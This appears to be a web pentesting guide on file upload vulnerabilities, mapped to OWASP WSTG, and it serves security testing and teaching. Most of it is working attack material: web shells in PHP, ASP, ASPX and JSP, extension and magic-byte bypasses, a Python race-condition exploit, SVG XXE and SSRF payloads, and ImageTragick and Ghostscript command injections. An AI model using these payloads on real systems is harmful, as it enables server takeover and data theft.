# File Upload Vulnerabilities

> **OWASP Mapping:** WSTG-BUSL-08 — Testing for Upload of Unexpected File Types
> **OWASP Top 10:** A04:2021 — Insecure Design
> **CWE:** CWE-434
> **Detection Risk:** Medium
> **Impact Risk:** Critical

---

## Strategic Overview

File upload vulnerabilities arise when an application allows users to upload files without sufficient validation of file type, content, or storage location. The impact ranges from stored cross-site scripting (XSS) through SVG or HTML uploads to remote code execution (RCE) via web shell deployment.

File upload is one of the most direct paths to RCE in web applications. If an attacker can upload a file with executable server-side code (PHP, ASP, JSP) and access it through the web server, the server will execute it. Even when direct code execution is not possible, uploaded files can serve as vectors for XSS, XXE, denial of service, or overwriting critical application files.

The attack surface includes: profile picture uploads, document attachment features, import functionality, avatar systems, file sharing features, and any endpoint that accepts file data.

## Technical Deep-Dive

### Extension Bypass Techniques

**Double extensions:**

```
shell.php.jpg        # Apache may process as PHP if misconfigured
shell.php.png
shell.asp.jpg
shell.jsp.xxx        # Unknown second extension, first executed
```

**Null byte injection (PHP < 5.3.4, older platforms):**

```
shell.php%00.jpg     # Null byte terminates filename at .php
shell.php\x00.jpg    # Raw null byte
shell.php%00.png
```

**Case variation:**

```
shell.pHp
shell.PhP
shell.PHP
shell.pHP
shell.Asp
shell.jSp
```

**Alternative extensions:**

```
# PHP alternatives
shell.php3
shell.php4
shell.php5
shell.php7
shell.pht
shell.phtml
shell.phps
shell.phar
shell.pgif

# ASP/ASPX alternatives
shell.asp
shell.aspx
shell.ashx
shell.asmx
shell.cer
shell.cshtml
shell.vbhtml

# JSP alternatives
shell.jsp
shell.jspx
shell.jsw
shell.jsv
shell.jspf

# Other
shell.shtml
shell.xhtml
shell.cgi
shell.pl
```

**Trailing characters and special names:**

```
shell.php.
shell.php...
shell.php;.jpg       # IIS semicolon parsing
shell.php::$DATA     # NTFS alternate data stream (Windows/IIS)
shell.php%20
shell.php%0a
shell.php%0d%0a
```

### Content-Type Validation Bypass

The Content-Type header in multipart uploads is client-controlled and trivially forged:

```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
------Boundary--
```

In Burp Suite: intercept the upload request, change `Content-Type: application/x-php` to `Content-Type: image/jpeg`.

### Magic Bytes Bypass

Applications that check file signatures (magic bytes) can be bypassed by prepending valid headers:

```
# GIF header + PHP code
GIF89a
<?php system($_GET['cmd']); ?>

# PNG header + PHP code (first 8 bytes of PNG)
\x89PNG\r\n\x1a\n
<?php system($_GET['cmd']); ?>

# JPEG header + PHP code
\xFF\xD8\xFF\xE0
<?php system($_GET['cmd']); ?>

# BMP header + PHP code
BM
<?php system($_GET['cmd']); ?>
```

**Creating magic byte payloads:**

```bash
# Create PHP shell with GIF header
echo -e 'GIF89a<?php system($_GET["cmd"]); ?>' > shell.php.gif

# Create PHP shell with valid JPEG header
printf '\xFF\xD8\xFF\xE0\x00\x10JFIF' > shell.php.jpg
echo '<?php system($_GET["cmd"]); ?>' >> shell.php.jpg

# Using exiftool to embed code in image metadata
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
mv image.jpg image.php.jpg
```

### Web Shell Upload and Execution

**Minimal web shells by language:**

```php
// PHP — one-liner
<?php system($_GET['cmd']); ?>

// PHP — eval-based
<?php eval($_POST['code']); ?>

// PHP — more stealthy
<?=`$_GET[c]`?>
```

```asp
<%-- ASP Classic --%>
<% eval request("cmd") %>
```

```aspx
<%-- ASPX --%>
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
Process p = new Process();
p.StartInfo.FileName = "cmd.exe";
p.StartInfo.Arguments = "/c " + Request["cmd"];
p.StartInfo.RedirectStandardOutput = true;
p.StartInfo.UseShellExecute = false;
p.Start();
Response.Write(p.StandardOutput.ReadToEnd());
%>
```

```jsp
<%-- JSP --%>
<%
Runtime rt = Runtime.getRuntime();
String[] cmd = {"/bin/sh", "-c", request.getParameter("cmd")};
Process p = rt.exec(cmd);
java.io.InputStream is = p.getInputStream();
int c;
while ((c = is.read()) != -1) out.print((char)c);
%>
```

### Path Traversal in File Upload

If the filename is used in constructing the storage path without sanitization:

```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file"; filename="../../../var/www/html/shell.php"
Content-Type: application/octet-stream

<?php system($_GET['cmd']); ?>
------Boundary--
```

**Variations:**

```
filename="....//....//....//var/www/html/shell.php"
filename="..%2F..%2F..%2Fvar/www/html/shell.php"
filename="..%252F..%252F..%252Fvar/www/html/shell.php"
filename="..\..\..\inetpub\wwwroot\shell.aspx"
```

### Race Condition in Upload-Then-Check

Some applications upload the file first, then validate it, and delete it if invalid. This creates a timing window:

```python
# Race condition exploit — access file between upload and deletion
import threading
import requests

upload_url = "http://target.com/upload"
shell_url = "http://target.com/uploads/shell.php"

def upload():
    while True:
        files = {'file': ('shell.php', '<?php system($_GET["cmd"]); ?>')}
        requests.post(upload_url, files=files)

def access():
    while True:
        r = requests.get(shell_url, params={'cmd': 'id'})
        if r.status_code == 200 and 'uid=' in r.text:
            print(f"[+] RCE achieved: {r.text}")
            return

# Launch threads
for _ in range(10):
    threading.Thread(target=upload, daemon=True).start()
for _ in range(10):
    threading.Thread(target=access, daemon=True).start()
```

### SVG Upload for XSS and XXE

**SVG for stored XSS:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <script>alert(document.domain)</script>
</svg>
```

**SVG for XXE:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="10" y="20">&xxe;</text>
</svg>
```

**SVG for SSRF:**

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://169.254.169.254/latest/meta-data/" />
</svg>
```

### Image Processing Exploits

**ImageMagick exploitation (ImageTragick — CVE-2016-3714):**

```
# MVG (Magick Vector Graphics) format payload
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg";|id; ")'
pop graphic-context

# SVG payload for ImageMagick
<image authenticate='ff" `id`;"'>
  <read filename="pdf:/etc/passwd"/>
  <get width="base-width" height="base-height" />
  <resize geometry="400x400" />
  <write filename="test.png" />
</image>

# Ghostscript exploitation
%!PS
userdict /setpagedevice undef
save
legal
{ null restore } stopped { pop } if
{ legal } stopped { pop } if
restore
mark /OutputFile (%pipe%id) currentdevice putdeviceprops
```

### Polyglot Files

Files that are simultaneously valid in multiple formats:

```bash
# Create a JPEG/PHP polyglot
# Valid JPEG that also executes as PHP

# Using exiftool to embed PHP in JPEG comment
exiftool -Comment='<?php system($_GET["cmd"]); ?>' legit.jpg
# Rename to .php if extension check is bypassable
cp legit.jpg shell.php.jpg

# GIF/PHP polyglot (simpler)
echo -e 'GIF89a\n<?php system($_GET["cmd"]); ?>\n' > polyglot.gif.php

# PDF/PHP polyglot
# PDF header followed by PHP code after %%EOF
```

### Cloud Storage Upload Bypass

**Direct S3 upload (presigned URL abuse):**

```
# If the application generates presigned S3 URLs for upload:
# 1. Intercept the presigned URL
# 2. Modify the filename/key in the URL
# 3. Upload to a different path

# Check if the S3 bucket serves content with correct MIME type
# HTML files served as text/html enable XSS
PUT /uploads/profile.html HTTP/1.1
Host: bucket-name.s3.amazonaws.com
Content-Type: text/html

<script>alert(document.domain)</script>
```

**Azure Blob Storage:**

```
# Check if blob container has public read access
# Upload HTML/SVG for XSS if content is served directly
https://account.blob.core.windows.net/uploads/evil.html
```

### .htaccess Upload

If you can upload a .htaccess file to an Apache server:

```apache
# Make .txt files executable as PHP
AddType application/x-httpd-php .txt

# Or make all files in directory executable
SetHandler application/x-httpd-php

# Enable specific extension
AddHandler php-script .evil
```

Then upload `shell.txt` or `shell.evil` containing PHP code.

### Burp Suite Methodology

1. **Repeater for upload testing:** Intercept upload requests and modify filename, Content-Type, and file content. Test each bypass technique systematically.
2. **Intruder for extension fuzzing:** Load a wordlist of executable extensions and fuzz the filename parameter.
3. **Identify upload storage location:** After successful upload, determine the URL where files are stored. Check response headers, HTML source, and common paths (/uploads/, /media/, /static/).
4. **Test .htaccess upload:** On Apache servers, attempt uploading .htaccess to change file handling rules.

### Upload Testing Checklist

```
1. [ ] Upload a normal image — confirm baseline behavior
2. [ ] Change extension to .php/.asp/.jsp — test extension filtering
3. [ ] Try double extensions (.php.jpg, .php.png)
4. [ ] Try null byte (.php%00.jpg)
5. [ ] Try alternative extensions (.phtml, .phar, .php5)
6. [ ] Change Content-Type to image/jpeg with PHP content
7. [ ] Add magic bytes (GIF89a) before PHP code
8. [ ] Try path traversal in filename (../shell.php)
9. [ ] Upload SVG with XSS/XXE
10. [ ] Upload .htaccess (Apache)
11. [ ] Upload web.config (IIS)
12. [ ] Upload polyglot file
13. [ ] Test race condition (upload then immediate access)
14. [ ] Check for file overwrite capability
15. [ ] Test filename length limits
16. [ ] Upload very large file (DoS testing)
```

## Detection & Mitigation Awareness

**Common defenses:**

- Extension allowlisting (only permit known-safe extensions)
- Content-Type validation (server-side re-detection, not trusting client header)
- Magic byte verification (checking file signatures)
- File re-processing (re-encoding images strips embedded code)
- Storing uploads outside the webroot
- Serving uploads from a different domain (isolating XSS)
- Randomizing stored filenames (preventing direct access)
- Using cloud storage with proper Content-Type headers

**Detection indicators:**

- Web shell file signatures in uploaded content
- Executable extensions in upload directories
- Suspicious process execution from web server process
- File creation in web-accessible directories outside normal upload flow

## Cross-References

- [Stored XSS](../07-client-side-attacks/xss-stored.md) — SVG/HTML uploads as stored XSS vectors
- [Web Shell Deployment](../14-post-exploitation/web-shell-deployment.md) — post-upload shell usage and persistence
- [XXE Attacks](xxe.md) — XXE via SVG file upload
- [Path Traversal](path-traversal.md) — directory traversal in upload filenames

## References

- OWASP Testing Guide: WSTG-BUSL-08
- OWASP Unrestricted File Upload Prevention Cheat Sheet
- PortSwigger Web Security Academy: File Upload Vulnerabilities
- ImageTragick (CVE-2016-3714): https://imagetragick.com/
- PayloadsAllTheThings File Upload: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files
